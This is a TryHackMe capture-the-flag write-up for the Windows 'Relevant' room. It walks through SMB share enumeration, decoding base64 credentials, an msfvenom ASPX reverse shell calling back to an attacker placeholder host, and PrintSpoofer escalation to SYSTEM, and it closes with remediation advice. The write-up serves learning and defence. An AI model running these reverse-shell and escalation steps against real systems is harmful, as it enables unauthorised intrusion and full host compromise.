# TryHackMe — Relevant

| | |
|---|---|
| **Platform** | TryHackMe |
| **Difficulty** | Medium |
| **OS** | Windows Server 2016 |
| **Date** | 2026-12-03 |
| **Skills** | SMB share enumeration, base64-encoded credentials, IIS on a non-standard port, ASPX reverse shell, `SeImpersonatePrivilege` → PrintSpoofer |

> Flags and passwords are redacted, following TryHackMe's write-up guidelines.

## Summary

1. An SMB share named `nt4wrksv`, which is not one of Windows' default shares, allows anonymous read access and holds `passwords.txt` with two base64-encoded credential pairs.
2. Only one of the two accounts is real. That account has **write** access to the same share.
3. A second IIS instance on port **49663** serves that share's contents over HTTP, so a file written over SMB can be executed over the web. An ASPX reverse shell gives a shell as the IIS application pool account.
4. That service account has `SeImpersonatePrivilege` enabled. **PrintSpoofer** turns it into `NT AUTHORITY\SYSTEM`.

This was my first Windows machine, so the write-up spells out the Windows equivalents of the Linux steps I'm used to.

## 1. Reconnaissance

```bash
sudo nmap -p- --min-rate 1000 -T4 -oN ports.txt <TARGET>
```

```
Not shown: 65527 filtered tcp ports (no-response)
PORT      STATE SERVICE
80/tcp    open  http
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
445/tcp   open  microsoft-ds
3389/tcp  open  ms-wbt-server
49663/tcp open  unknown
49666/tcp open  unknown
49667/tcp open  unknown
```

Scanning all 65535 ports mattered here: three of the eight open ports are above 49000, and the default nmap scan would have missed all of them. One of them turned out to be the way in.

What each port is on a Windows host:

| Port | Service | Linux equivalent |
|---|---|---|
| 80 | HTTP, usually IIS | Apache / nginx |
| 135 | MSRPC, inter-process communication between machines | — |
| 139 / 445 | SMB, network file shares | Samba / NFS |
| 3389 | RDP, remote graphical desktop | SSH, but with a screen |
| 49663+ | Dynamic RPC range, or any service that asked for a free port | — |

```bash
nmap -p 80,135,139,445,3389 -sV -sC -oN serveis.txt <TARGET>
```

```
139/tcp open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp open  microsoft-ds  Windows Server 2016 Standard Evaluation 14393 microsoft-ds
3389/tcp open ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info:
|   Target_Name: RELEVANT
|   NetBIOS_Computer_Name: RELEVANT
|_  Product_Version: 10.0.14393
| smb-security-mode:
|   account_used: guest
|_  message_signing: disabled (dangerous, but default)
| smb-os-discovery:
|   OS: Windows Server 2016 Standard Evaluation 14393
|   Computer name: Relevant
|_  Workgroup: WORKGROUP
```

Three useful facts: it's **Windows Server 2016, build 14393**; it's in a workgroup, so no Active Directory domain; and SMB accepted the **guest** account during the scan, which is the Windows version of an anonymous FTP login.

A second pass on the remaining ports:

```bash
nmap -p 80,135,49663,49666,49667 -sV -sC -oN serveis2.txt <TARGET>
```

```
80/tcp    open  http    Microsoft IIS httpd 10.0
135/tcp   open  msrpc   Microsoft Windows RPC
49663/tcp open  unknown
49666/tcp open  unknown
49667/tcp open  unknown
```

### Port 80

Default IIS welcome page, nothing in the HTML source.

```bash
gobuster dir -u http://<TARGET> -w /usr/share/wordlists/dirb/common.txt -x asp,aspx,html,txt -o web.txt
```

No results. The extensions matter: IIS serves dynamic pages as **`.asp`** (classic) and **`.aspx`** (ASP.NET), never `.php`. Carrying `-x php` over from a Linux box would have tested nothing.

## 2. SMB enumeration

```bash
smbclient -L //<TARGET> -N
```

```
        Sharename       Type      Comment
        ---------       ----      -------
        ADMIN$          Disk      Remote Admin
        C$              Disk      Default share
        IPC$            IPC       Remote IPC
        nt4wrksv        Disk
```

`-N` means "no password", which is how you try anonymous or guest access. The trailing `$` marks a hidden share, and the first three are created by Windows on every host:

| Share | What it is |
|---|---|
| `ADMIN$` | Maps to `C:\Windows`. Administrators only |
| `C$` | The whole C: drive. Administrators only |
| `IPC$` | Not a folder at all, but a named-pipe channel for inter-process communication |

**`nt4wrksv` is the only one somebody created.** That is where to look.

```
$ smbclient //<TARGET>/nt4wrksv -N
smb: \> ls
  passwords.txt                       A       98  Sat Jul 25 17:15:33 2020
smb: \> get passwords.txt
```

```
[User Passwords - Encoded]
Qm9iIC0gI<redacted>
QmlsbCAtI<redacted>
```

"Encoded", not "hashed", and the strings use only letters, digits, `+` and `/` with `=` padding at the end: that's **base64**.

```bash
echo 'Qm9iIC0gI<redacted>' | base64 -d
```

```
Bob - <redacted>
Bill - <redacted>
```

**Dead end:** my first instinct was to throw this at hashcat. That was a category error. A hash is one-way and can only be attacked by guessing; an encoding is reversible with no key at all, and base64 decodes in one command. The file header said "Encoded" and I read past it.

## 3. Validating the credentials

Two accounts and port 3389 open is an obvious combination, so I tried RDP first:

```bash
xfreerdp /v:<TARGET> /u:Bob /p:'<redacted>' /cert:ignore
```

```
ERRCONNECT_ACCESS_DENIED [0x00020016]
```

```bash
xfreerdp /v:<TARGET> /u:Bill /p:'<redacted>' /cert:ignore
```

```
ERRCONNECT_PASSWORD_CERTAINLY_EXPIRED [0x0002000F]
```

Two different errors, and neither is trustworthy: freerdp's messages are vague, and "password certainly expired" does not mean the password is correct. A failed RDP login also doesn't mean the account is fake, because RDP additionally requires membership in **Administrators** or **Remote Desktop Users**. A valid account without that membership gets rejected exactly like this.

So I validated the credentials against SMB instead, with **nxc** (NetExec, the successor to crackmapexec):

```bash
nxc smb <TARGET> -u Bill -p '<redacted>'
```

```
SMB  <TARGET>  445  RELEVANT  [+] Relevant\Bill:<redacted> (Guest)
```

```bash
nxc smb <TARGET> -u Bob -p '<redacted>'
```

```
SMB  <TARGET>  445  RELEVANT  [+] Relevant\Bob:<redacted>
```

**The `(Guest)` tag is the whole answer.** Windows did not recognise `Bill`, so it fell back to the guest account and let the session through — exactly what it would do for a made-up username. The `[+]` is misleading on its own. Bob has no such tag, so Bob is a real account with that password. Bill is a decoy.

```bash
nxc smb <TARGET> -u Bob -p '<redacted>' --shares
```

```
Share           Permissions     Remark
-----           -----------     ------
ADMIN$                          Remote Admin
C$                              Default share
IPC$            READ            Remote IPC
nt4wrksv        READ,WRITE
```

Bob can **write** to `nt4wrksv`.

**Dead end:** before checking permissions I tried to open `ADMIN$`, which is an administrative default share that a non-admin account can never reach. Enumerating permissions first answers that in one command.

## 4. From writable share to code execution

Write access to a folder is not execution. Something has to run the file. Ports 49666 and 49667 returned nothing in a browser, but **49663** served the same default IIS page as port 80 — a second IIS site. If it serves the same directory the share points at, the share name should appear in its URL path:

```
http://<TARGET>:49663/nt4wrksv/passwords.txt
```

That returned the file contents. The chain is now closed: **write over SMB, execute over HTTP.**

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ATTACKER_IP> LPORT=4444 -f aspx -o shell.aspx
```

`-f aspx` because this is IIS, and `x64` to match Server 2016.

```bash
nc -lvnp 4444          # listener first
```

```
$ smbclient //<TARGET>/nt4wrksv -U Bob%'<redacted>'
smb: \> put shell.aspx
```

Then opening `http://<TARGET>:49663/nt4wrksv/shell.aspx` in a browser:

```
connect to [<ATTACKER_IP>] from (UNKNOWN) [<TARGET>] 49756
Microsoft Windows [Version 10.0.14393]
c:\windows\system32\inetsrv>whoami
iis apppool\defaultapppool
```

`iis apppool\defaultapppool` is the IIS application pool identity: a low-privilege service account that exists only to serve the website. It is the Windows counterpart of `www-data`.

The Linux-to-Windows command map I needed from here on:

| Linux | Windows |
|---|---|
| `ls` | `dir` |
| `cat` | `type` |
| `pwd` | `cd` with no argument |
| `find / -name x` | `dir /s /b C:\x` |
| `sudo -l` | `whoami /priv` |
| `systemctl status x` | `sc query x` |
| GTFOBins | LOLBAS |

```
c:\windows\system32\inetsrv>dir C:\Users
<DIR>          .NET v4.5
<DIR>          .NET v4.5 Classic
<DIR>          Administrator
<DIR>          Bob
<DIR>          Public

c:\windows\system32\inetsrv>type C:\Users\Bob\Desktop\user.txt
<redacted>
```

The two `.NET` entries are IIS service profiles, not people.

## 5. Privilege escalation — SeImpersonatePrivilege

Windows privilege escalation is not about SUID bits or a sudoers file. It is about **privileges**: discrete capabilities granted to an account, independent of file permissions.

```
c:\windows\system32\inetsrv>whoami /priv
```

```
Privilege Name                Description                               State
============================= ========================================= ========
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeAuditPrivilege              Generate security audits                  Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
SeCreateGlobalPrivilege       Create global objects                     Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
```

Three of the four enabled privileges are routine. **`SeImpersonatePrivilege` is not.** It lets the account take the access token of a client that has authenticated to it and act as that client. IIS legitimately needs this to serve requests on behalf of visitors. The abuse is to coerce a process running as SYSTEM into authenticating to you, then steal its token.

The exploit family for this is known as the "potato" attacks — PrintSpoofer, RoguePotato, JuicyPotato, SweetPotato — which differ only in how they trigger that connection. They are not CVEs against a specific build, so `searchsploit` does not list them; the binaries live on GitHub.

For Server 2016 I used **PrintSpoofer**, which abuses the Print Spooler service over a named pipe. It only works if that service is running:

```
c:\windows\system32\inetsrv>sc query spooler
SERVICE_NAME: spooler
        STATE              : 4  RUNNING
```

I uploaded `PrintSpoofer64.exe` from the project's Releases page to the same share, which lands it in the IIS web root:

```
c:\windows\system32\inetsrv>dir C:\inetpub\wwwroot\nt4wrksv
                98 passwords.txt
            27,136 PrintSpoofer64.exe
             3,406 shell.aspx
```

```
c:\windows\system32\inetsrv>C:\inetpub\wwwroot\nt4wrksv\PrintSpoofer64.exe -i -c cmd.exe
[+] Found privilege: SeImpersonatePrivilege
[+] Named pipe listening...
[+] CreateProcessAsUser() OK
Microsoft Windows [Version 10.0.14393]

C:\Windows\system32>whoami
nt authority\system
```

`-i` attaches the new process to the current console, which is what you want from a `nc` shell; `-d` would spawn it on a graphical desktop session instead, which is useless without a screen.

```
C:\Windows\system32>type C:\Users\Administrator\Desktop\root.txt
<redacted>
```

`NT AUTHORITY\SYSTEM` is the root equivalent, and over the OS itself it holds even more authority than the Administrator account.

## 6. Alternative paths, ruled out

The room states there is more than one route in, so I enumerated the remaining ports from the inside, as SYSTEM:

```
C:\Windows\system32>netstat -ano | findstr LISTENING
  TCP    0.0.0.0:80             LISTENING       4
  TCP    0.0.0.0:135            LISTENING       848
  TCP    0.0.0.0:445            LISTENING       4
  TCP    0.0.0.0:3389           LISTENING       1000
  TCP    0.0.0.0:5985           LISTENING       4
  TCP    0.0.0.0:47001          LISTENING       4
  TCP    0.0.0.0:49663          LISTENING       4
  TCP    0.0.0.0:49666          LISTENING       1604
  TCP    0.0.0.0:49667          LISTENING       992
  ...
```

```
C:\Windows\system32>tasklist /fi "pid eq 1604"
spoolsv.exe                   1604 Services                   0     15,404 K

C:\Windows\system32>tasklist /fi "pid eq 992"
svchost.exe                    992 Services                   0     54,756 K
```

- **49666** is `spoolsv.exe`, the Print Spooler — the same service PrintSpoofer abused, listening on a dynamic RPC port.
- **49667** is `svchost.exe`, the generic host process for Windows services. Not a service in itself, just a container.

Neither was an entry point. The one that would have been is **5985 — WinRM**, Windows' PowerShell remoting service and the closest thing to SSH on a Windows host. It listens internally but nmap reported it `filtered`, and with Bob's credentials:

```bash
evil-winrm -i <TARGET> -u Bob -p '<redacted>'
```

```
Error: Cannot establish connection to remote endpoint. Check credentials and network.
Error: HTTPClient::ConnectTimeoutError: execution expired
```

A connection timeout, not an authentication failure: the host firewall blocks 5985 from outside. So the WinRM path **does not exist** from an attacker's position on this network.

Worth noting that even if it had worked, it would not have been the same machine. WinRM with Bob's credentials lands you as `Relevant\Bob`, a normal user with no `SeImpersonatePrivilege`, so PrintSpoofer would not apply and the escalation would have to be found somewhere else entirely:

| Path | Account obtained | Escalation |
|---|---|---|
| ASPX shell via IIS :49663 | `iis apppool\defaultapppool` | `SeImpersonatePrivilege` → PrintSpoofer |
| WinRM with Bob's credentials | `Relevant\Bob` | not reachable; would need a different route |

**Dead end:** I twice dismissed the three high ports as uninteresting because nmap labelled them `unknown`, and only checked them after exhausting the web and SMB. `unknown` means nmap failed to fingerprint the service, not that nothing is there — and 49663 was the entire way in. On Windows, open a browser against every unidentified port before writing it off.

## Attack chain

```
nmap -p- → 445 (SMB) + 49663 (second IIS site)
         → smbclient -L: nt4wrksv, the only non-default share
         → anonymous read: passwords.txt, base64 → Bob (real) / Bill (decoy, exposed by nxc's "(Guest)")
         → nxc --shares as Bob: nt4wrksv = READ,WRITE
         → http://TARGET:49663/nt4wrksv/ serves the share
         → put shell.aspx over SMB, execute over HTTP → iis apppool\defaultapppool
         → whoami /priv: SeImpersonatePrivilege Enabled
         → PrintSpoofer64.exe -i -c cmd.exe → NT AUTHORITY\SYSTEM
```

## Root causes and remediation

| Issue | Fix |
|---|---|
| SMB share readable by anonymous/guest sessions | Disable the guest account and require authentication on every share (`RestrictNullSessAccess`) |
| Credentials stored in a plaintext file on a network share | Use a password manager or a secrets store; never a file on a share, encoded or not |
| Base64 treated as protection | Base64 is an encoding with no key. It provides zero confidentiality |
| The same directory is both SMB-writable and served by IIS | Separate the file share from the web root. A user who can write to a web-served folder has remote code execution |
| IIS allowed to execute uploaded `.aspx` files from a user-writable path | Disable script execution on upload directories (`handlers` section / `<add name="..." />` removal in `web.config`) |
| `SeImpersonatePrivilege` on the application pool identity | Run the pool under a least-privilege identity and remove the privilege where the application does not need it |
| Print Spooler running on a server that does not print | Disable the Spooler service on non-print servers; it is a recurring escalation vector |
| Decoy account left in the credentials file | Irrelevant to the fix, but it shows why credential hygiene matters: the real pair worked |

## Lessons learned

- **Scan all ports on Windows hosts.** The way in was on 49663, far outside nmap's default range.
- **`unknown` from nmap is not `nothing`.** Point a browser at every unidentified port before dismissing it.
- **Match the extensions to the server.** IIS executes `.asp` and `.aspx`; `.php` tests nothing.
- **A `$` on a share name means Windows created it.** The share without one is the one someone added, and the one worth enumerating.
- **"Encoded" is not "hashed".** One reverses in a single command, the other only yields to guessing. Read the header before reaching for hashcat.
- **`(Guest)` in nxc output means the account does not exist.** A `[+]` alone proves nothing: Windows falls back to the guest session for any unrecognised username.
- **An RDP rejection does not invalidate credentials.** RDP needs group membership on top of a valid password. Verify credentials against SMB, which only needs the password to be right.
- **A writable directory is only useful if something executes what lands in it.** Find the executor first; the payload format follows from it.
- **`whoami /priv` is the Windows `sudo -l`.** Run it the moment you get a shell.
- **`SeImpersonatePrivilege` on a service account is effectively SYSTEM.** Memorise the potato family; it is one of the most common Windows escalations and carries no CVE, so `searchsploit` will not find it.
- **Enumerate from the inside once you own the box.** `netstat -ano` plus `tasklist /fi` is how you learn what the external scan could not see, and it is what ruled the WinRM path out with evidence rather than a guess.
